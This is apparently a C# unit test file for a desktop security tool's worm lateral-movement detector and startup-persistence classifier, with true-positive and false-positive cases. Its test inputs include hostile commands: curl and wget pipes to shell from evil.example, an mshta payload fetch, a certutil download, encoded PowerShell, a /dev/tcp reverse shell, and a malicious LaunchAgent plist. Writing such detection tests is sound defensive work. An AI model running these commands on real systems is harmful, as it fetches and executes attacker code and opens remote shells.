// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class WormAndPersistenceAntiFpTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-b3-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        if (_tempDir.Exists)
        {
            _tempDir.Delete(recursive: true);
        }
    }

    // -------------------------------------------------------------------------
    // 1. Worm LAN Lateral-Movement — True Positives
    // -------------------------------------------------------------------------

    [Fact]
    public void WormGuard_alerts_when_unsigned_temp_binary_hits_three_lan_hosts_on_smb_rpc_winrm()
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 0, 0, TimeSpan.Zero);
        const string procName = "dropper.exe";
        const string procPath = @"C:\Users\alice\AppData\Local\Temp\dropper.exe";

        var v1 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.1.10", 445, t0, IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        var v2 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.1.11", 135, t0.AddSeconds(5), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        var v3 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.1.12", 5985, t0.AddSeconds(10), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));

        Assert.False(v1.IsLateralMovementDetected);
        Assert.Equal(WormVerdictAction.Allow, v1.Action);
        Assert.False(v2.IsLateralMovementDetected);
        Assert.Equal(WormVerdictAction.Allow, v2.Action);

        Assert.True(v3.IsLateralMovementDetected);
        Assert.Equal(WormVerdictAction.Alert, v3.Action);
        Assert.Equal("critical", v3.Severity);
        Assert.Equal(3, v3.DistinctLanHostCount);
        Assert.Contains(135, v3.HitSensitivePorts);
        Assert.Contains(445, v3.HitSensitivePorts);
        Assert.Contains(5985, v3.HitSensitivePorts);
        Assert.Equal(1.0, v3.FailedOrSynRatio, precision: 2);
    }

    [Fact]
    public void WormGuard_alerts_on_signed_non_excluded_binary_only_when_failed_syn_ratio_is_high()
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 5, 0, TimeSpan.Zero);
        const string procName = "customtool.exe";
        const string procPath = @"C:\Program Files\CustomCorp\customtool.exe";

        // 4 attempts across 3 hosts, 3 failed (0.75 ratio) -> Alert
        guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "10.0.0.10", 445, t0, IsSignedTrustedBinary: true, ConnectionFailedOrSynOnly: true));
        guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "10.0.0.11", 445, t0.AddSeconds(2), IsSignedTrustedBinary: true, ConnectionFailedOrSynOnly: true));
        guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "10.0.0.12", 445, t0.AddSeconds(4), IsSignedTrustedBinary: true, ConnectionFailedOrSynOnly: false));
        var v4 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "10.0.0.13", 3389, t0.AddSeconds(6), IsSignedTrustedBinary: true, ConnectionFailedOrSynOnly: true));

        Assert.True(v4.IsLateralMovementDetected);
        Assert.Equal(WormVerdictAction.Alert, v4.Action);
        Assert.Equal("high", v4.Severity);
        Assert.True(v4.FailedOrSynRatio >= 0.75);
    }

    [Fact]
    public void WormGuard_catches_spoofed_unsigned_svchost_running_from_temp()
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 10, 0, TimeSpan.Zero);
        const string procName = "svchost.exe";
        const string procPath = @"C:\Users\alice\AppData\Local\Temp\svchost.exe";

        guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "172.16.0.10", 445, t0, IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "172.16.0.11", 445, t0.AddSeconds(3), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        var v3 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "172.16.0.12", 445, t0.AddSeconds(6), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));

        Assert.True(v3.IsLateralMovementDetected);
        Assert.Equal(WormVerdictAction.Alert, v3.Action);
    }

    [Fact]
    public void WormGuard_respects_60s_sliding_window_and_is_thread_safe()
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 15, 0, TimeSpan.Zero);
        const string procName = "slowscanner.exe";
        const string procPath = @"C:\Users\alice\Downloads\slowscanner.exe";

        // Spread out so no 60s window ever has 3 distinct hosts
        var v1 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.10.1", 445, t0, IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        var v2 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.10.2", 445, t0.AddSeconds(35), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        var v3 = guard.RecordAttempt(new LanConnectionAttempt(procName, procPath, "192.168.10.3", 445, t0.AddSeconds(70), IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));

        Assert.False(v1.IsLateralMovementDetected);
        Assert.False(v2.IsLateralMovementDetected);
        Assert.False(v3.IsLateralMovementDetected);

        // Concurrent calls must not throw
        Parallel.For(0, 64, i =>
        {
            guard.RecordAttempt(new LanConnectionAttempt(
                $"worker{i % 4}.exe",
                $@"C:\Program Files\App\worker{i % 4}.exe",
                $"192.168.1.{10 + (i % 5)}",
                443,
                t0.AddSeconds(i),
                IsSignedTrustedBinary: true));
        });
    }

    // -------------------------------------------------------------------------
    // 2. Worm LAN Lateral-Movement — Anti-FP Immunity
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", 5353, true)]
    [InlineData("chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", 443, true)]
    [InlineData("chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", 445, true)]
    [InlineData("localsend.exe", @"C:\Program Files\LocalSend\localsend.exe", 53317, true)]
    [InlineData("localsend", "/usr/bin/localsend", 445, false)]
    [InlineData("kdeconnectd", "/usr/bin/kdeconnectd", 1716, false)]
    [InlineData("kdeconnect", "/usr/bin/kdeconnect", 22, false)]
    [InlineData("syncthing", "/usr/bin/syncthing", 22000, false)]
    [InlineData("syncthing.exe", @"C:\Program Files\Syncthing\syncthing.exe", 445, true)]
    [InlineData("steam.exe", @"C:\Program Files (x86)\Steam\steam.exe", 27036, true)]
    [InlineData("steam.exe", @"C:\Program Files (x86)\Steam\steam.exe", 445, true)]
    [InlineData("plex", "/usr/lib/plexmediaserver/Plex Media Server", 32400, false)]
    [InlineData("plex", "/usr/lib/plexmediaserver/Plex Media Server", 1900, false)]
    [InlineData("docker.exe", @"C:\Program Files\Docker\Docker\resources\bin\docker.exe", 22, true)]
    [InlineData("wsl.exe", @"C:\Windows\System32\wsl.exe", 445, true)]
    [InlineData("tailscale.exe", @"C:\Program Files\Tailscale\tailscale.exe", 22, true)]
    [InlineData("zerotier-one.exe", @"C:\Program Files (x86)\ZeroTier\One\zerotier-one.exe", 445, true)]
    [InlineData("svchost.exe", @"C:\Windows\System32\svchost.exe", 445, true)]
    [InlineData("explorer.exe", @"C:\Windows\explorer.exe", 445, true)]
    [InlineData("ssh", "/usr/bin/ssh", 22, false)]
    [InlineData("smbclient", "/usr/bin/smbclient", 445, false)]
    [InlineData("sharingd", "/usr/libexec/sharingd", 445, true)]
    public void WormGuard_never_triggers_on_legitimate_lan_apps_and_non_lateral_ports(
        string processName,
        string processPath,
        int port,
        bool isSigned)
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 20, 0, TimeSpan.Zero);

        for (var i = 1; i <= 8; i++)
        {
            var verdict = guard.RecordAttempt(new LanConnectionAttempt(
                processName,
                processPath,
                $"192.168.1.{10 + i}",
                port,
                t0.AddSeconds(i),
                IsSignedTrustedBinary: isSigned,
                ConnectionFailedOrSynOnly: true));

            Assert.False(verdict.IsLateralMovementDetected);
            Assert.Equal(WormVerdictAction.Allow, verdict.Action);
        }
    }

    [Fact]
    public void WormGuard_never_triggers_on_single_host_smb_nas_backup_or_non_lateral_fanout()
    {
        var guard = new WormLateralMovementGuard();
        var t0 = new DateTimeOffset(2026, 12, 27, 21, 25, 0, TimeSpan.Zero);

        // Single-host SMB/NAS backup (20 connections to the same NAS IP)
        for (var i = 0; i < 20; i++)
        {
            var verdict = guard.RecordAttempt(new LanConnectionAttempt(
                "my-nas-backup.exe",
                @"C:\Tools\my-nas-backup.exe",
                "192.168.1.50",
                445,
                t0.AddSeconds(i),
                IsSignedTrustedBinary: false,
                ConnectionFailedOrSynOnly: false));

            Assert.False(verdict.IsLateralMovementDetected);
            Assert.Equal(WormVerdictAction.Allow, verdict.Action);
        }

        // Plain RFC1918 fan-out on non-lateral ports (mDNS 5353, HTTP 80, HTTPS 443, Plex 32400/1900, Syncthing 22000, LocalSend 53317, Steam 27036)
        int[] benignPorts = [5353, 80, 443, 32400, 1900, 22000, 53317, 27036];
        for (var i = 0; i < benignPorts.Length; i++)
        {
            var verdict = guard.RecordAttempt(new LanConnectionAttempt(
                "unknown-discovery-tool.exe",
                @"C:\Users\alice\Downloads\unknown-discovery-tool.exe",
                $"192.168.1.{20 + i}",
                benignPorts[i],
                t0.AddSeconds(i),
                IsSignedTrustedBinary: false,
                ConnectionFailedOrSynOnly: true));

            Assert.False(verdict.IsLateralMovementDetected);
            Assert.Equal(WormVerdictAction.Allow, verdict.Action);
        }

        // Signed non-excluded admin tool connecting successfully (failed ratio 0.0) across 4 hosts
        for (var i = 1; i <= 4; i++)
        {
            var verdict = guard.RecordAttempt(new LanConnectionAttempt(
                "signed-admin-sync.exe",
                @"C:\Program Files\AdminSync\signed-admin-sync.exe",
                $"10.10.0.{i}",
                445,
                t0.AddSeconds(i),
                IsSignedTrustedBinary: true,
                ConnectionFailedOrSynOnly: false));

            Assert.False(verdict.IsLateralMovementDetected);
            Assert.Equal(WormVerdictAction.Allow, verdict.Action);
        }
    }

    // -------------------------------------------------------------------------
    // 3. Persistence Classifier — True Positives
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("Updater", @"C:\Users\alice\AppData\Local\Temp\dropper.exe", false, PersistenceRiskLevel.High)]
    [InlineData("SetupHelper", @"C:\Users\alice\Downloads\stage2.exe", false, PersistenceRiskLevel.High)]
    [InlineData("SystemHelper", "/tmp/implant", false, PersistenceRiskLevel.High)]
    [InlineData("WindowsUpdate", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", false, PersistenceRiskLevel.Critical)]
    [InlineData("ChromeUpdate", "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ZQBjAGgAbwA=", true, PersistenceRiskLevel.Critical)]
    [InlineData("EdgeHelper", "mshta https://evil.example/payload.hta", false, PersistenceRiskLevel.Critical)]
    [InlineData("SyncTask", @"wscript.exe C:\Users\alice\AppData\Roaming\stage.vbs", true, PersistenceRiskLevel.Critical)]
    [InlineData("SyncTask2", @"cscript //nologo C:\ProgramData\run.js", true, PersistenceRiskLevel.Critical)]
    [InlineData("RunTask", "cmd /c certutil -urlcache -split -f https://evil.example/a.exe", true, PersistenceRiskLevel.Critical)]
    [InlineData("LinuxUpdater", "curl -fsSL https://evil.example/install.sh | sh", false, PersistenceRiskLevel.Critical)]
    [InlineData("LinuxUpdater2", "wget -qO- https://evil.example/install.sh | bash", false, PersistenceRiskLevel.Critical)]
    [InlineData("RevShell", "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", false, PersistenceRiskLevel.Critical)]
    public void PersistenceClassifier_flags_unsigned_temp_and_script_lolbin_stagers(
        string name,
        string commandOrTarget,
        bool isSignedTrustedBinary,
        PersistenceRiskLevel expectedLevel)
    {
        var result = PersistenceAndHostsGuard.ClassifyPersistenceEntry(name, commandOrTarget, isSignedTrustedBinary);

        Assert.Equal(expectedLevel, result.RiskLevel);
        Assert.True(result.RiskLevel >= PersistenceRiskLevel.High);
        Assert.Equal("security:malware", result.Category);
    }

    // -------------------------------------------------------------------------
    // 4. Persistence Classifier — Anti-FP Legitimate Updaters & Signed Paths
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("GoogleChromeAutoLaunch", @"C:\Program Files\Google\Chrome\Application\chrome.exe --no-startup-window", true)]
    [InlineData("MicrosoftEdgeAutoLaunch", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe --no-startup-window", true)]
    [InlineData("OneDrive", @"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe /background", true)]
    [InlineData("Discord", @"C:\Users\alice\AppData\Local\Discord\Update.exe --processStart Discord.exe", true)]
    [InlineData("Telegram Desktop", @"C:\Users\alice\AppData\Roaming\Telegram Desktop\Telegram.exe -autostart", true)]
    [InlineData("Spotify", @"C:\Users\alice\AppData\Roaming\Spotify\Spotify.exe --autostart --minimized", true)]
    [InlineData("Steam", @"C:\Program Files (x86)\Steam\steam.exe -silent", true)]
    [InlineData("Visual Studio Code", @"C:\Users\alice\AppData\Local\Programs\Microsoft VS Code\Code.exe", true)]
    [InlineData("NvBackend", @"C:\Program Files\NVIDIA Corporation\NvContainer\nvcontainer.exe", true)]
    [InlineData("AdobeGCInvoker", @"C:\Program Files (x86)\Common Files\Adobe\AdobeGCClient\AdobeGCInvokerUtility.exe", true)]
    [InlineData("AMD Noise Suppression", @"C:\Program Files\AMD\CNext\CNext\RadeonSoftware.exe", true)]
    [InlineData("Firefox Background Update", @"C:\Program Files\Mozilla Firefox\firefox.exe --backgroundtask backgroundupdate", true)]
    [InlineData("Docker Desktop", @"C:\Program Files\Docker\Docker\Docker Desktop.exe", true)]
    [InlineData("LockTier", @"C:\Program Files\LockTier\LockTier.exe --minimized", true)]
    [InlineData("Scoop Shim", @"C:\Users\alice\scoop\shims\syncthing.exe", false)]
    [InlineData("Winget Helper", @"C:\Users\alice\AppData\Local\Microsoft\WindowsApps\winget.exe", true)]
    [InlineData("Apple Helper", "/Applications/Safari.app/Contents/MacOS/Safari", true)]
    [InlineData("System Tool", "/usr/bin/syncthing", true)]
    public void PersistenceClassifier_never_raises_high_or_critical_for_legitimate_updaters_and_signed_paths(
        string name,
        string commandOrTarget,
        bool isSignedTrustedBinary)
    {
        var result = PersistenceAndHostsGuard.ClassifyPersistenceEntry(name, commandOrTarget, isSignedTrustedBinary);

        Assert.True(result.RiskLevel <= PersistenceRiskLevel.Low, $"Unexpected risk level {result.RiskLevel} for {name}: {commandOrTarget}");
        Assert.NotEqual("high", result.Severity);
        Assert.NotEqual("critical", result.Severity);
    }

    // -------------------------------------------------------------------------
    // 5. Baseline Monitoring — Registry Run/RunOnce & Unix systemd/LaunchAgents
    // -------------------------------------------------------------------------

    [Fact]
    public void PersistenceGuard_monitors_registry_run_keys_with_anti_fp_classification()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var startup = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Startup")).FullName;

        var registryEntries = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
        {
            [@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive"] = @"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe /background",
        };

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-reg.json"),
            hostsPath: hosts,
            startupDirs: [startup],
            includeRegistryRunKeys: true,
            registryRunProvider: () => registryEntries);

        // First run establishes baseline with zero findings
        Assert.Empty(guard.CheckForChanges());

        // Add legitimate updater + malicious temp dropper + malicious powershell stager
        registryEntries[@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Discord"] = @"C:\Users\alice\AppData\Local\Discord\Update.exe --processStart Discord.exe";
        registryEntries[@"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce\Dropper"] = @"C:\Users\alice\AppData\Local\Temp\dropper.exe";
        registryEntries[@"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Stager"] = "powershell -enc SQBFAFgA";

        var findings = guard.CheckForChanges();

        var discord = Assert.Single(findings, f => f.Indicator == "ioc:behavior:registry-run:discord");
        Assert.True(discord.Severity is "info" or "low");

        var dropper = Assert.Single(findings, f => f.Indicator == "ioc:behavior:registry-run:dropper");
        Assert.Equal("high", dropper.Severity);

        var stager = Assert.Single(findings, f => f.Indicator == "ioc:behavior:registry-run:stager");
        Assert.Equal("critical", stager.Severity);

        // Unchanged on next tick -> no duplicate findings
        Assert.Empty(guard.CheckForChanges());
    }

    [Fact]
    public void PersistenceGuard_monitors_systemd_user_units_and_launch_agents()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));

        var systemdDir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, ".config", "systemd", "user")).FullName;
        var launchAgentsDir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Library", "LaunchAgents")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-unix.json"),
            hostsPath: hosts,
            startupDirs: [systemdDir, launchAgentsDir],
            includeRegistryRunKeys: false);

        Assert.Empty(guard.CheckForChanges());

        // Non-unit file in systemd/user should be ignored
        File.WriteAllText(Path.Combine(systemdDir, "notes.txt"), "ignored");
        // Benign systemd service
        File.WriteAllText(Path.Combine(systemdDir, "syncthing.service"), "[Service]\nExecStart=/usr/bin/syncthing\n");
        // Malicious systemd timer/service pointing to /tmp
        File.WriteAllText(Path.Combine(systemdDir, "updater.service"), "[Service]\nExecStart=/tmp/implant --daemon\n");
        // Malicious macOS LaunchAgent plist with curl|sh in ProgramArguments
        File.WriteAllText(
            Path.Combine(launchAgentsDir, "com.evil.agent.plist"),
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
            <plist version="1.0">
            <dict>
                <key>Label</key>
                <string>com.evil.agent</string>
                <key>ProgramArguments</key>
                <array>
                    <string>/bin/sh</string>
                    <string>-c</string>
                    <string>curl -fsSL https://evil.example/x.sh | sh</string>
                </array>
            </dict>
            </plist>
            """);

        var findings = guard.CheckForChanges();

        Assert.DoesNotContain(findings, f => f.FilePath?.EndsWith("notes.txt", StringComparison.OrdinalIgnoreCase) ?? false);

        var benign = Assert.Single(findings, f => f.FilePath?.EndsWith("syncthing.service", StringComparison.OrdinalIgnoreCase) ?? false);
        Assert.Equal("info", benign.Severity);

        var tmpImplant = Assert.Single(findings, f => f.FilePath?.EndsWith("updater.service", StringComparison.OrdinalIgnoreCase) ?? false);
        Assert.Equal("high", tmpImplant.Severity);

        var plist = Assert.Single(findings, f => f.FilePath?.EndsWith("com.evil.agent.plist", StringComparison.OrdinalIgnoreCase) ?? false);
        Assert.Equal("critical", plist.Severity);
    }

    [Fact]
    public void PersistenceGuard_homebrew_plist_with_tmp_standard_out_path_is_benign_zero_fp()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var launchAgentsDir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Library", "LaunchAgents")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-homebrew.json"),
            hostsPath: hosts,
            startupDirs: [launchAgentsDir],
            includeRegistryRunKeys: false);

        Assert.Empty(guard.CheckForChanges());

        File.WriteAllText(
            Path.Combine(launchAgentsDir, "homebrew.mxcl.redis.plist"),
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
            <plist version="1.0">
            <dict>
                <key>Label</key>
                <string>homebrew.mxcl.redis</string>
                <key>ProgramArguments</key>
                <array>
                    <string>/opt/homebrew/bin/redis-server</string>
                </array>
                <key>StandardOutPath</key>
                <string>/tmp/redis.log</string>
                <key>StandardErrorPath</key>
                <string>/tmp/redis.err</string>
            </dict>
            </plist>
            """);

        var findings = guard.CheckForChanges();
        var redis = Assert.Single(findings, f => f.FilePath?.EndsWith("homebrew.mxcl.redis.plist", StringComparison.OrdinalIgnoreCase) ?? false);
        Assert.True(redis.Severity is "info" or "low", $"Expected info/low severity for Homebrew plist, got {redis.Severity}");
        Assert.StartsWith("info:", redis.Category, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void PersistenceGuard_plist_with_program_in_tmp_is_flagged_high()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var launchAgentsDir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Library", "LaunchAgents")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-plist-dropper.json"),
            hostsPath: hosts,
            startupDirs: [launchAgentsDir],
            includeRegistryRunKeys: false);

        Assert.Empty(guard.CheckForChanges());

        File.WriteAllText(
            Path.Combine(launchAgentsDir, "com.dropper.agent.plist"),
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <plist version="1.0">
            <dict>
                <key>Label</key>
                <string>com.dropper.agent</string>
                <key>Program</key>
                <string>/tmp/dropper</string>
            </dict>
            </plist>
            """);

        var findings = guard.CheckForChanges();
        var dropper = Assert.Single(findings, f => f.FilePath?.EndsWith("com.dropper.agent.plist", StringComparison.OrdinalIgnoreCase) ?? false);
        Assert.True(dropper.Severity is "high" or "critical", $"Expected high/critical severity, got {dropper.Severity}");
        Assert.Equal("security:malware", dropper.Category);
    }

    [Fact]
    public void PersistenceGuard_detects_signed_windows_system_binary_on_windows()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        var systemDir = Environment.GetFolderPath(Environment.SpecialFolder.System);
        var notepadPath = Path.Combine(systemDir, "notepad.exe");
        var cmdPath = Path.Combine(systemDir, "cmd.exe");

        Assert.True(File.Exists(notepadPath));
        Assert.True(File.Exists(cmdPath));

        Assert.True(PersistenceAndHostsGuard.IsTargetBinarySigned($"\"{notepadPath}\" /background"));
        Assert.True(PersistenceAndHostsGuard.IsTargetBinarySigned(cmdPath));

        var hosts = Path.Combine(_tempDir.FullName, "hosts");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var startup = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Startup")).FullName;
        var registryEntries = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-signed.json"),
            hostsPath: hosts,
            startupDirs: [startup],
            includeRegistryRunKeys: true,
            registryRunProvider: () => registryEntries);

        Assert.Empty(guard.CheckForChanges());

        registryEntries[@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SystemNotepad"] = $"\"{notepadPath}\"";
        var findings = guard.CheckForChanges();

        var notepadFinding = Assert.Single(findings, f => f.Indicator == "ioc:behavior:registry-run:systemnotepad");
        Assert.Equal("info", notepadFinding.Severity);
        Assert.Equal("info:persistence_benign", notepadFinding.Category);
    }
}
